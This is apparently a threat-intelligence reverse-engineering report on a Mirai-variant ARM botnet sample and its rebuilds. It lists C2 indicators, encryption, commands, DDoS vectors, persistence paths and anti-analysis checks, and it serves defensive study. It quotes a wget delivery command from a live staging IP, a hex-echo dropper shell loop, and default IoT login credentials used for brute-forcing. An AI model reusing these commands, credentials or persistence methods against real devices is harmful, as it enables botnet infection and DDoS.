# Detailed Reverse Engineering Report — `b741717cf459434a_arm7.elf` (`wowowcow.dns.army`)

## 1. Executive Summary
- **Family**: Advanced custom variant of the **Mirai IoT Botnet** (`clang 18.1.6` / `zig-bootstrap` + `musl libc`, static, stripped)
- **File**: `b741717cf459434a_arm7.elf` (`275,860 B`, `ELF 32-bit LSB ARM EABI5 hard-float`, not UPX-packed)
- **SHA-256**: `b741717cf459434a4eda585e196036d01d118ca44ac9979d1767e9a9c7cd5842`
- **Capture**: `2026-12-05T19:26:18.245Z` on the `telnet` honeypot (`root`) from `77.239.124.166`
- **Delivery command**: `wget -q http://77.239.124.166:8080/bins/arm7 -O .f`
- **Ghidra pseudo-C**: `decompiled/b741717cf459434a_arm7.c` (`170` exported functions)

## 2. Indicators of Compromise (IOC)
| Type | Value | Notes |
|---|---|---|
| C2 Domain | `wowowcow.dns.army` | TCP port `29527` (`0x7357`), resolved via DNS-over-TCP `8.8.8.8:53` (`A` + `TXT`) |
| C2 / Staging IP | `77.239.124.166` | IPv4 fallback for the C2 (`29527`) + HTTP payload server (`8080`, `GET /bins/%s`) |
| STUN Server | `stun.l.google.com:19302` | Fallback `74.125.250.129`, used to detect the bot's public IP |
| Execution Marker | `alone in tokyo` | Confirmation string / marker |
| Log / Lock / Spoof | `/var/.lg`, `/var/.%x%x`, `AF_UNIX` abstract lock | Process spoofing (`argv[0]` + `prctl`): `telnetd`, `udhcpc`, `inetd`, `ntpclient`, `watchdog`, `klogd`, `upnpd`, `dhclient` |
| Persistence | `/var/spool/cron/crontabs/root`, `/etc/rc.local`, `/etc/inittab`, `/etc/init.d/rcS`, `/etc/profile.d/rc.sh` | Triggerable via C2 command `type 11` (`FUN_000482dc`) |
| Telnet Scanner Channel | `./.f telnet; echo EXECDONE` | `cp /bin/echo .f 2>/dev/null; echo -ne '...'` or `GET /bins/%s HTTP/1.0` |

## 3. Architecture & Encryption
1. **Encrypted string table (`main` `0x5211c..0x53028`)**:
   - Allocates 61 slots (`calloc(61, 8)` on `DAT_000867ec`, 56 populated).
   - It does not use Mirai's classic `0xdeadbeef` XOR for config strings: it uses a custom **256 B RC4-style S-box + 32-bit LFSR (`0xd800a4`) + bit-shuffle** cipher (`FUN_00039a00`, `FUN_00039de0`, `FUN_000398c4`, S-box key at `0x39dd0`).
2. **Encrypted C2 protocol (`0x56edc..0x599bc`)**:
   - Initial handshake with magic `0xcafebabe` (`0x57b78`), followed by a key exchange (`FUN_000394c0`) that enables **ChaCha20** (`FUN_00037a50`, `"expand 32-byte k"`).
   - Framing (`FUN_00037454`, `FUN_00038110`): 8-byte header `(u8 type, u8 pad_len, u16be len, u32be hash)` + `64..128 B` of random padding + payload; integrity verified with a custom 64-bit hash (`FUN_000377ac`, seed `0x5fb1232a`).

## 4. C2 Commands (`0x586f0..0x599bc`)
- `type 4`: Keepalive / Pong (`c2_send_pkt(..., 4, 0)`)
- `type 5`: Clean termination (stops the two killers and exits)
- `type 6`: `FUN_00038624` — Starts a DDoS attack (dual-fork watchdog + worker)
- `type 7`: `FUN_00038460` — Arbitrary command execution (`<shell> -c <cmd>`)
- `type 8`: Host telemetry (`uname`, `getcwd`, local IP, `/proc/meminfo`, `/proc/cpuinfo`, public IP via STUN)
- `type 9`: `FUN_0003905c` / `FUN_0003911c` — **Interactive PTY reverse shell** (`/dev/ptmx`, `/dev/pts/%d`)
- `type 10`: `FUN_00038f54` / `FUN_00038c08` — **TCP proxy / tunnel** (`select` relay in `FUN_00038930`)
- `type 11`: `FUN_000482dc` — Persistence installation (cron, `inittab`, `rc.local`, `rcS`, `profile.d`)

## 5. DDoS Modules (`PTR_FUN_00015474`, 14 active vectors)
| ID | Function | Vector |
|---|---|---|
| `0` | `FUN_00042e6c` | UDP `SOCK_DGRAM` flood (`udpplain`) |
| `1` | `FUN_0004467c` | Raw UDP IP flood |
| `2` | `FUN_0003febc` | Raw TCP SYN flood (60 B header, 20 B TCP options) |
| `3` | `FUN_0003cc58` | Raw TCP ACK flood (`0x1050`) |
| `4` | `FUN_00040a08` | Raw TCP SYN flood variant (64 B header, 24 B options) |
| `5` | `FUN_0003edd4` | TCP STOMP flood (`connect` + raw `PSH\|ACK` `0x1850`) |
| `6` | `FUN_0003bda4` | IP-in-IP (`proto 4`) UDP flood |
| `7` | `FUN_0003a238` | GRE (`proto 0x2f`) IPv4+UDP flood (`greip`) |
| `8` | `FUN_0003b15c` | Raw ICMP Echo (`type 8`) flood |
| `9` | `FUN_0003e4c0` | Non-blocking TCP `SOCK_STREAM` flood (`1024` sockets) |
| `10` | `FUN_00041564` | Raw TCP SYN flood with randomized OS TCP option profiles |
| `11` | `FUN_000454f0` | Valve Source Engine (VSE) UDP flood (`\xff\xff\xff\xffTSource Engine`) |
| `13` | `FUN_00042160` | Spoofed UDP reflection/amplification flood |
| `14` | `FUN_0003da60` | Raw TCP ACK flood variant |

## 6. Telnet Scanner, Dropper & Killer
- **Scanner (`FUN_0004a920`, L13208–17543)**: SYN scan on TCP/23, brute-force with **162 credential pairs** (`.rodata 0x15f08..0x16418`, including `root:7ujMko0vizxv`, `default:S2fGqNFs`, `admin:Xpon@Olt9417#`, `root:xc3511`), no HTTP exploits. Identifies the architecture via `/bin/busybox cat /proc/self/exe` (`mips`, `mpsl`, `arm4e`, `arm5e`, `arm7`, `arm64`, `ppc`, `x64`, `x86`).
- **6 embedded mini-ELF droppers**: decrypted with the Mirai key `0xdeadbeef` (`&DAT_00015eba`) for hex-echo loading (`cp /bin/echo .f`) when `wget`/`curl` are not available.
- **Killer 1 (`FUN_00047b4c`)**: scans `/proc/<pid>` every `250 ms` (`SIGKILL` for processes that are `(deleted)`, have no `PT_LOAD`, or run from `/tmp/`, `/var/tmp/`, `/root/`, `/dev/shm/`, `/mnt/`).
- **Killer 2 (`FUN_00048264`)**: terminates `wget`, `curl`, `tftp`, `ftp`, `mount`, `chmod`, `socat`, `echo`.
- **Anti-analysis**: checks DMI paths (`VMware,VirtualBox,KVM,Microsoft,QEMU`) and sniffers (`tcpdump,wireshark,tshark,dumpcap`); sets `/proc/self/oom_score_adj` to `-1000`.

---

## 7. Rebuild v2 — `420a0da33d0530df_arm7.elf` (`2026-12-05T20:27 UTC`)
The attacker (`77.239.124.166:8080/bins/arm7`) distributed a new build (`278,400 B`, `+2,540 B`, `173` Ghidra functions in `decompiled/420a0da33d0530df_arm7.c`, SHA-256 `420a0da33d0530dfe4d5d027b66ceedc6bd2dac0e755fb789a96fa4be27f584b`):

- **Unchanged**: C2 (`wowowcow.dns.army:29527` / `77.239.124.166`), ChaCha20, RC4+LFSR S-box, and all DDoS vectors.
- **New features found by static diff**:
  1. **String marker**: `libcow.so` -> `libbird.so`; added the word `alive` to the scanner dictionary.
  2. **CPU & ARM sub-arch fingerprinting**: new `FUN_0005ab68` (`sys_sched_getaffinity`, `r7=0xf2`) to count CPU cores + ~16 `strstr` calls on `/proc/cpuinfo` (`Cortex-A5/A7/A8/A9/A15/A17`, `ARM1176`, `ARM926`, `ARM7TDMI`, `XScale`, `v7l/v6l/v5l/v4l`); replaced `arm4e` with `arm4o`/`arm5o` in `FUN_00051110`.
  3. **More resilient hex-echo dropper**: automatic search for a writable directory (`for d in /var /var/tmp /dev /dev/shm /data /etc /mnt /tmp; do [ -w "$d" ] && cd "$d" && break; done; cp /bin/echo .f ...`, `0x15420`).
  4. **Killer self-exclusion & watchdog**: `FUN_000615ec` excludes `/var/.` from the killer `FUN_00046444` (avoids killing `/var/.f`), and both killers (`FUN_00047e84`, `FUN_000484a4`) check `getppid() != 1` (`FUN_00063928`) to terminate if the parent process dies.

---

## 8. Rebuilds v3–v5 (`2026-12-05T22:29` – `2026-12-06T02:07 UTC`)
The operator (`77.239.124[.]166:8080/bins/arm7`) released **three further recompilations** in ~4 hours (same `Clang 18.1.6` / `zig-bootstrap` toolchain, same RC4+LFSR S-box `0xd800a4`):

| Build | Timestamp (UTC) | Size | SHA-256 | Main changes |
|---|---|---|---|---|
| **v3** | `2026-12-05 22:29` | `280,140 B` | `07186f4abeacea51df35cea5a621049a1cfdf0e0a718ecdc946103ca5db75698` | Writable-directory fallback (`/var` → `/tmp` → `/dev`), `/tmp/.lg`, marker `JOINED` |
| **v4** | `2026-12-06 00:19` | `290,184 B` | `9f425d4a808c6bc791e6bf65d7a6bb9209f489919434abb7b6cf919fe429af1e` | Scan of 16 writable directories (`for d in /tmp /var/tmp ...`), ELF fingerprint via `od -An -tx1 -N24 /bin/busybox` (`A''H_DONE`), `cortex-a8`, `/dev/watchdog*` killer |
| **v5** | `2026-12-06 02:07` | `311,104 B` | `b17fb91f18f121fb218af7f4f6014b1d5e6d6f0ac0781c4269615c7179195919` | **Full Linux persistence suite** (`decompiled/b17fb91f18f121fb_arm7.c`, `31,592` lines): `/var/spool/cron/crontabs` & `/etc/crontabs/root` (`*/10 * * * *`), `/etc/systemd/system` (`Description=system-update`), `/etc/supervisor/conf.d` & `/etc/supervisord.d`, `/etc/init.d/rcS`, `/etc/inittab`, `/etc/profile.d`, `/etc/rc.local`, `/dev/shm/.ofxwd`, `/proc/self/exe` self-copy, extended watchdog (`/dev/misc/watchdog`, `/dev/watchdog0.wdt`, `/dev/wdt`) |
